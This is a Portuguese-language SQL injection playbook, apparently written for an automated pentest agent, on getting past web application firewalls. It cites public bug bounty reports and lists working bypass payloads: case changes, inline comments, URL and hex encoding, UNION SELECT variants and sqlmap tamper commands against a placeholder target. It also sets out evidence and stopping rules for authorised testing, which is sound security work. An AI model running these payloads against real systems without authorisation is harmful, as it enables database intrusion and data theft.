---
title: SQLi — WAF e bypass de filtros
tags: [sqli, waf, bypass, akamai, encoding, comentario, case, inline, union-bypass, tamper]
upstream: hexbrainai.com (HackerOne #403616 Zomato Akamai, #258582 Zomato WAF, #549355 Starbucks WAF, #894325 Razer signature, #383127 Valve Akamai)
---

# SQLi — WAF e bypass de filtros

> WAF bloqueia assinatura, não a semântica. O bypass vem de **encoding**,
> **comentários**, **case**, **operadores alternativos** e **divergência de
> parser** entre WAF e banco. A prova continua sendo a injeção executada.

## Quando usar

- Um payload claro retorna 403/bloqueio, mas a injeção parece existir.
- O alvo está atrás de Akamai/Cloudflare/AWS WAF/ModSecurity.
- Você quer reabilitar `UNION`/`SLEEP`/aspas bloqueados.

## 1. Ordem de bypass (barato → caro)

1. **Case**: `SeLeCt`, `sLeEp`, `UnIoN`.
2. **Comentários inline**: `/*!50000UNION*/`, `/**/`, `-- -`, `#`.
3. **Encoding**: `%27` (aspa), `%20`/`%09`/`%0a` (espaço), dupla codificação.
4. **Operadores alternativos**: `||` por `OR`, `&&` por `AND`, `BETWEEN`, `LIKE`.
5. **Funções alternativas**: `BENCHMARK` por `SLEEP`, `EXTRACTVALUE` por `UPDATEXML`.
6. **Divergência de parser** (chunked, HPP, `X-Forwarded-*`).

## 2. Espaço e palavra-chave

```sql
'/**/UNION/**/SELECT/**/1,2,3-- -
'%09UNION%09SELECT%091,2,3-- -
'%0aUNION%0aSELECT%0a1,2,3-- -
' UnIoN SeLeCt 1,2,3-- -
```

## 3. Aspas bloqueadas

- Use `0x...` hex ou `CHAR()` para strings: `WHERE name=0x61646d696e`.
- Escape com `\` ou duplique (`''`) se o escape for o problema.

## 4. Bypass de assinatura do gateway (Razer #894325)

`TransID` no fortumo: a assinatura era validada **depois** de um parse
divergente → injeção com "Bypassing Signature Validation". Sinal: assinatura
sobre uma string que o backend reparseia de forma diferente (encoding/dup).

## 5. Tamper do sqlmap

```bash
sqlmap -u "https://ALVO/x?id=1" --tamper=space2comment,between,randomcase,charencode
sqlmap -u "https://ALVO/x?id=1" --tamper=htmlencode   # caso XML (Starbucks #531051)
```

Starbucks #531051 usou `--tamper htmlencode` porque o corpo era XML.

## 6. Confirmar que o bypass funcionou

O `403` que vira `200` **não basta**: prove a injeção (erro/atraso/dado) na
mesma requisição que passou. Sem efeito SQL, é só WAF frouxo.

## Evidência mínima (`record_finding`)

- `payload` original (bloqueado) + `payload` bypass (aceito).
- `evidence`: o efeito SQL do payload bypass (erro/atraso/dado), com o WAF
  contornado.
- `control_evidence`: o payload original retornando 403 (mostra o bloqueio) e a
  versão benigna sem efeito.
- `impact`: mesma prova de SQLi.

## Cobertura (`record_coverage`)

- `case` — variação de caixa?
- `comentario` — inline/`--`/`#`?
- `encoding` — URL/dupla/hex?
- `operador` — `||`/`&&`/`LIKE`?
- `funcao` — BENCHMARK/alternativa?
- `tamper` — script usado?

## Falsos positivos e kill signals

- `200` do WAF (página de bloqueio) confundido com sucesso.
- Payload "aceito" mas sem efeito SQL (é só eco).
- WAF bloqueia **todas** as variantes → sem bypass.
- Divergência de parser que não chega ao banco.
- `tamper` que muda o payload a ponto de quebrar a query (erro genérico).

## Orçamento e parada

- Rode a matriz case/comentário/encoding uma vez; não fuzze 1000 payloads.
- Só escale o bypass para "achado" com efeito SQL comprovado.
- Se o WAF é rígido e não há efeito, registre e siga.
